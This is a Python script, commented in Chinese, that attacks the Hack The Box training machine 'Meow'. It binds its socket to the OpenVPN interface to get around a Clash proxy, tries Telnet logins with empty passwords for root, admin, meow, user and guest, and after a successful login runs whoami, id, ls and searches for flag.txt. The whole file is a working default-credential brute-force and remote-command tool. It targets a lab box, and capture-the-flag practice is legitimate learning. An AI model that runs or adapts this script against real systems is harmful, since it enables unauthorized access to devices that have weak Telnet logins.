#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
绕过Clash VPN的Telnet攻击
通过绑定到OpenVPN接口来避免Clash干扰
"""

import socket
import time
import sys

def get_openvpn_ip():
    """获取OpenVPN接口的IP地址"""
    import subprocess
    
    try:
        result = subprocess.run(
            ['ipconfig'],
            capture_output=True,
            text=True,
            timeout=5
        )
        
        lines = result.stdout.split('\n')
        in_openvpn = False
        
        for i, line in enumerate(lines):
            # 查找OpenVPN适配器
            if 'tap' in line.lower() or 'tun' in line.lower() or 'openvpn' in line.lower():
                in_openvpn = True
            elif line.strip() and not line.startswith(' '):
                in_openvpn = False
            
            # 在OpenVPN适配器中查找IPv4地址
            if in_openvpn and 'IPv4' in line and '10.10.' in line:
                # 提取IP地址
                parts = line.split(':')
                if len(parts) > 1:
                    ip = parts[1].strip().split('(')[0].strip()
                    return ip
        
        return None
        
    except Exception as e:
        print(f"[-] 获取OpenVPN IP失败: {e}")
        return None

def telnet_attack_bypass_clash(host, port, username, password="", local_ip=None):
    """绕过Clash的Telnet攻击"""
    print(f"\n[*] 尝试登录: {username}:{password if password else '(空密码)'}")
    print("=" * 60)
    
    try:
        # 创建socket
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(30)
        
        # 如果提供了本地IP，绑定到OpenVPN接口
        if local_ip:
            print(f"[*] 绑定到OpenVPN接口: {local_ip}")
            try:
                sock.bind((local_ip, 0))
                print("[+] 成功绑定到OpenVPN接口")
            except Exception as e:
                print(f"[-] 绑定失败: {e}，使用默认接口")
        
        # 连接
        print(f"[*] 连接到 {host}:{port}...")
        start = time.time()
        sock.connect((host, port))
        elapsed = time.time() - start
        print(f"[+] 连接成功! 耗时: {elapsed:.2f}秒")
        
        # 设置为非阻塞
        sock.setblocking(False)
        
        # 等待初始数据
        print("[*] 等待初始数据...")
        time.sleep(3)
        
        initial_data = b''
        for _ in range(20):
            try:
                chunk = sock.recv(4096)
                if chunk:
                    initial_data += chunk
                    print(f"  [+] 接收 {len(chunk)} 字节")
            except BlockingIOError:
                pass
            time.sleep(0.2)
        
        if initial_data:
            text = initial_data.decode('utf-8', errors='ignore')
            print(f"[+] 初始数据:\n{text[:200]}")
        else:
            print("[-] 未收到初始数据")
        
        # 发送用户名
        print(f"[*] 发送用户名: {username}")
        sock.send(username.encode() + b'\r\n')
        time.sleep(2)
        
        # 读取密码提示
        pwd_prompt = b''
        for _ in range(10):
            try:
                chunk = sock.recv(4096)
                if chunk:
                    pwd_prompt += chunk
            except BlockingIOError:
                pass
            time.sleep(0.2)
        
        if pwd_prompt:
            print(f"[+] 密码提示: {pwd_prompt.decode('utf-8', errors='ignore')[:100]}")
        
        # 发送密码
        print(f"[*] 发送密码: {'(空)' if not password else password}")
        sock.send(password.encode() + b'\r\n')
        time.sleep(3)
        
        # 读取登录响应
        response = b''
        for _ in range(20):
            try:
                chunk = sock.recv(8192)
                if chunk:
                    response += chunk
            except BlockingIOError:
                pass
            time.sleep(0.2)
        
        if response:
            response_text = response.decode('utf-8', errors='ignore')
            print(f"[+] 登录响应:\n{response_text[:300]}")
            
            # 检查成功标志
            if any(x in response_text for x in ['$', '#', '@', 'welcome', 'Welcome', 'meow']):
                print(f"\n{'='*60}")
                print("[+] 登录成功!")
                print(f"{'='*60}\n")
                return True, sock
        
        sock.close()
        return False, None
        
    except Exception as e:
        print(f"[-] 错误: {e}")
        return False, None

def execute_commands(sock, commands):
    """执行命令"""
    print("\n" + "=" * 60)
    print("执行命令")
    print("=" * 60 + "\n")
    
    for cmd in commands:
        print(f"$ {cmd}")
        print("-" * 60)
        
        try:
            sock.send(cmd.encode() + b'\r\n')
            time.sleep(2)
            
            output = b''
            for _ in range(15):
                try:
                    chunk = sock.recv(8192)
                    if chunk:
                        output += chunk
                except BlockingIOError:
                    pass
                time.sleep(0.2)
            
            if output:
                print(output.decode('utf-8', errors='ignore'))
            else:
                print("(无输出)")
                
        except Exception as e:
            print(f"错误: {e}")
        
        print()

def main():
    host = "10.129.98.72"
    port = 23
    
    print("=" * 60)
    print("HTB Meow 攻击 - 绕过Clash VPN")
    print("=" * 60)
    print(f"目标: {host}:{port}")
    print(f"时间: {time.strftime('%Y-%m-%d %H:%M:%S')}")
    print("=" * 60)
    
    # 获取OpenVPN IP
    print("\n[*] 检测OpenVPN接口...")
    openvpn_ip = get_openvpn_ip()
    
    if openvpn_ip:
        print(f"[+] 找到OpenVPN IP: {openvpn_ip}")
        print("[*] 将绑定到此接口以绕过Clash")
    else:
        print("[-] 未找到OpenVPN IP")
        print("[*] 将使用默认路由（可能被Clash干扰）")
    
    # 尝试登录
    usernames = ["root", "admin", "meow", "user", "guest"]
    
    for username in usernames:
        success, sock = telnet_attack_bypass_clash(host, port, username, "", openvpn_ip)
        
        if success:
            commands = [
                "whoami",
                "id",
                "pwd",
                "ls -la",
                "cat flag.txt",
                "cat /root/flag.txt",
                "find / -name 'flag.txt' 2>/dev/null"
            ]
            
            execute_commands(sock, commands)
            
            print("\n" + "=" * 60)
            print("[+] 攻击完成!")
            print("=" * 60)
            
            sock.close()
            return True
        
        print(f"[-] 用户名 '{username}' 失败\n")
        time.sleep(1)
    
    print("\n" + "=" * 60)
    print("[-] 所有尝试都失败了")
    print("=" * 60)
    print("\n建议:")
    print("1. 临时关闭Clash VPN (右键托盘图标 -> 退出)")
    print("2. 保持OpenVPN运行")
    print("3. 重新运行此脚本")
    
    return False

if __name__ == "__main__":
    try:
        success = main()
        sys.exit(0 if success else 1)
    except KeyboardInterrupt:
        print("\n\n[*] 攻击被中断")
        sys.exit(1)
